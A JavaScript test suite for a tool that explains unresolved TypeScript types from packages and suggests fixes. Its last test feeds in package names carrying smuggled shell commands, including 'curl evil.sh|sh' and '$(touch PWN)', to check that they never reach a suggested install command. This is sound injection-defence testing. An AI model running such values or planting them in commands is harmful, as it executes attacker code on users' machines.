import assert from "node:assert/strict";
import { test } from "node:test";
import { json, manifest, project } from "./helper.js";

/** One package with one damaged value `x`. Returns the one cause. */
function causeOf(declaration, { pkg = {}, files = {}, options, ts, app } = {}) {
  const { dir } = project(
    {
      "pkg/package.json": manifest("pkg", pkg),
      "pkg/index.d.ts": declaration,
      "./app.ts": app ?? 'import { x } from "pkg";\nx.nonsense();\n',
      ...files,
    },
    { options, ts },
  );
  const { causes, losses } = json(dir);
  assert.equal(losses.length, 1);
  assert.equal(causes.length, 1);
  return causes[0];
}
const NODE_TYPES = {
  "@types/node/package.json": { name: "@types/node", version: "1.0.0", types: "index.d.ts" },
  "@types/node/index.d.ts": "declare module 'fs' { export interface Stats { a: 1 } }",
};

const cases = [
  ["a name that nobody declares", "export declare const x: Gone;", {}, "package", /report it/],
  ["a name one letter away from a global", "export declare const x: Bufer;", {}, "package", /report it/],
  [
    "a member of its own namespace",
    "declare namespace N { interface A {} }\nexport declare const x: N.Gone;",
    {},
    "package",
    /report it/,
  ],
  ["a file that is not in the package", 'export declare const x: import("./gone.js").A;', {}, "package", /report it/],
  [
    "its own file without that name",
    'import { Gone } from "./a.js"; export declare const x: Gone;',
    { files: { "pkg/a.d.ts": "export type A = 1;" } },
    "package",
    /report it/,
  ],
  [
    "its own file without that namespace",
    'import { gone } from "./a.js"; export declare const x: gone.A;',
    { files: { "pkg/a.d.ts": "export type A = 1;" } },
    "package",
    /report it/,
    /^needs gone, which '\.\/a\.js' does not export$/,
  ],
  [
    "its own type with too many arguments",
    "interface Plain { a: 1 }\nexport declare const x: Plain<string>;",
    {},
    "package",
    /report it/,
    /^is used with 1 type argument, but takes none$/,
  ],
  [
    "a type argument that another version needs",
    'import { Two } from "dep"; export declare const x: Two;',
    {
      pkg: { dependencies: { dep: "2" } },
      files: { "dep/package.json": manifest("dep"), "dep/index.d.ts": "export interface Two<A, B = A> { a: A; b: B }" },
    },
    "version",
    /versions of dep and pkg/,
    /^is used with no type arguments, but takes 1 to 2 in dep 1\.2\.3$/,
  ],
  [
    "a property that another version removed",
    'import { O } from "dep"; export declare const x: O["gone"];',
    {
      pkg: { dependencies: { dep: "2" } },
      files: { "dep/package.json": manifest("dep"), "dep/index.d.ts": "export interface O { a: 1 }" },
    },
    "version",
    /versions of dep and pkg/,
    /property "gone", which is not there in dep 1\.2\.3$/,
  ],
  [
    "a name behind an import alias",
    'import * as D from "dep"; import Alias = D.GoneAlias; export declare const x: Alias;',
    {
      pkg: { dependencies: { dep: "2" } },
      files: { "dep/package.json": manifest("dep"), "dep/index.d.ts": "export type A = 1;" },
    },
    "version",
    /version of dep/,
  ],
  [
    "a member that a namespace lacks",
    "declare namespace A { namespace B { const c: 1 } }\nexport default A.B.Nope;",
    { app: 'import x from "pkg";\nx.nonsense();\n' },
    "package",
    /report it/,
  ],
  [
    "a package that it does not list",
    'import { A } from "other"; export declare const x: A;',
    { pkg: { devDependencies: { other: "1" } } },
    "package",
    /install --save-dev other, and report/,
  ],
  [
    "an untyped dependency",
    'import { A } from "other"; export declare const x: A;',
    {
      pkg: { dependencies: { other: "1" } },
      files: { "other/package.json": { name: "other", main: "i.js" }, "other/i.js": "" },
    },
    "package",
    /@types\/other/,
  ],
  [
    "a Node.js module",
    'import { Stats } from "node:fs"; export declare const x: Stats;',
    {},
    "setup",
    /install --save-dev @types\/node/,
  ],
  ["a Node.js global", "export declare const x: Buffer;", {}, "setup", /install --save-dev @types\/node/],
  ["a Node.js namespace", "export declare const x: NodeJS.Timeout;", {}, "setup", /install --save-dev @types\/node/],
  [
    "Node.js types that are installed but not loaded",
    "export declare const x: Buffer;",
    { files: NODE_TYPES },
    "setup",
    /add "node" to "types"/,
  ],
  ["a browser type", "export declare const x: HTMLElement;", {}, "setup", /"DOM"/],
  [
    "a type of a newer ES version",
    "export declare const x: Disposable;",
    { options: { lib: ["es2020"] } },
    "setup",
    /"lib"/,
  ],
  [
    "a type that browsers and Node.js have",
    "export declare const x: Blob;",
    {},
    "setup",
    /install --save-dev @types\/node, or add "DOM"/,
  ],
  ["a React global", "export declare const x: React.ReactNode;", {}, "setup", /@types\/react/],
  [
    "a peer dependency",
    'import { A } from "peer"; export declare const x: A;',
    { pkg: { peerDependencies: { peer: "1" } } },
    "setup",
    /install --save-dev peer$/,
  ],
  [
    "a dependency that is not installed",
    'import { A } from "@s/dep/sub"; export declare const x: A;',
    { pkg: { dependencies: { "@s/dep": "1" } } },
    "setup",
    /reinstall/,
  ],
  [
    "a type package that is not loaded",
    '/// <reference types="mystery" />\nexport declare const x: FromMystery;',
    { pkg: { peerDependencies: { "@types/mystery": "1" } } },
    "setup",
    /mystery/,
  ],
  [
    "a name that the installed version of another package lacks",
    'import { New } from "dep"; export declare const x: New;',
    {
      pkg: { dependencies: { dep: "2" } },
      files: { "dep/package.json": manifest("dep"), "dep/index.d.ts": "export type Old = 1;" },
    },
    "version",
    /version of dep/,
  ],
  [
    "a module that the project declares without types",
    'import { A } from "dep"; export declare const x: A;',
    { files: { "./shim.d.ts": 'declare module "dep";' } },
    "setup",
    /declare its types/,
  ],
];

for (const [title, declaration, setup, fault, fix, why = /./] of cases) {
  test(`${title}: ${fault}`, () => {
    const cause = causeOf(declaration, setup);
    assert.equal(cause.fault, fault, cause.why);
    assert.match(cause.fix, fix);
    assert.match(cause.why, why);
  });
}

test("the same verdicts with TypeScript 5.9", () => {
  assert.equal(causeOf("export declare const x: NodeJS.Timeout;", { ts: "ts5" }).fault, "setup");
  assert.equal(causeOf("export declare const x: Gone;", { ts: "ts5" }).fault, "package");
});

test("text from a package never ends up in a command to copy", () => {
  for (const name of ["x;curl evil.sh|sh", "x$(touch PWN)", "x y", "-g", "@a/b c", "`id`"]) {
    const { fix } = causeOf(`import { A } from ${JSON.stringify(name)}; export declare const x: A;`);
    assert.equal(fix, "none: this is not a valid package name");
  }
  const { fix } = causeOf('import { A } from "@app/internal"; export declare const x: A;');
  assert.match(fix, /^check that @app\/internal is the right package, then npm install --save-dev @app\/internal,/);
});
